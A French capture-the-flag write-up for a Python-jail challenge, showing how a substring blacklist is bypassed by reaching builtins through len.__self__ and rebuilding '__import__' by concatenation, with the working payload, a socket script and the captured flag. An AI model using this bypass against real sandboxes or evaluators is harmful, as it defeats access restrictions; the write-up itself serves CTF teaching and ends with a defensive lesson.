# Le gardien de Sanké

- Catégorie : misc
- Points : 250
- Date : 2026-12-04 UTC

## Énoncé court

`jail.py` évalue une expression sous blacklist. Il faut obtenir le flag sans écrire les sous-chaînes interdites directement dans le payload.

## Chaîne complète

1. La blacklist filtre notamment le nom d'import, mais l'expression `len` est un objet builtin dont `__self__` pointe vers le dictionnaire des builtins.
2. Les sous-chaînes interdites sont reconstruites par concaténation : `__` + `im` + `port` + `__`, puis `__` + `main` + `__`.
3. L'import de `__main__` donne accès à `FLAG`; le payload réellement exécuté est suivi de `exit` pour terminer proprement la jail.

## Commandes et sorties réelles

```bash
printf '%s\n%s\n' "len.__self__.__dict__['__'+'im'+'port'+'__']('__'+'main'+'__').FLAG" 'exit' | python3 jail.py
GN{92dba85fa4f7b0ed75f51d6509d942c4}
```

## Script complet

```python
#!/usr/bin/env python3
import socket
import sys

if len(sys.argv) != 3:
    raise SystemExit(f"usage: {sys.argv[0]} HOST PORT")

payload = "len.__self__.__dict__['__'+'im'+'port'+'__']('__'+'main'+'__').FLAG"
with socket.create_connection((sys.argv[1], int(sys.argv[2]))) as sock:
    print(sock.recv(4096).decode(errors="replace"), end="")
    sock.sendall((payload + "\nexit\n").encode())
    print(sock.recv(4096).decode(errors="replace"), end="")
```

## Tentatives ratées

Écrire directement `__import__` déclenchait la blacklist. Le pivot a été de ne jamais présenter le mot interdit comme une sous-chaîne continue, tout en le reconstruisant au runtime dans le dictionnaire des builtins.


## Leçon

Une blacklist par sous-chaînes n'est pas une isolation Python. Évaluer les objets accessibles depuis les builtins et tester les noms reconstruits par concaténation avant de conclure qu'un import est bloqué.

## Flag

```text
GN{92dba85fa4f7b0ed75f51d6509d942c4}
```

---

Katagiri
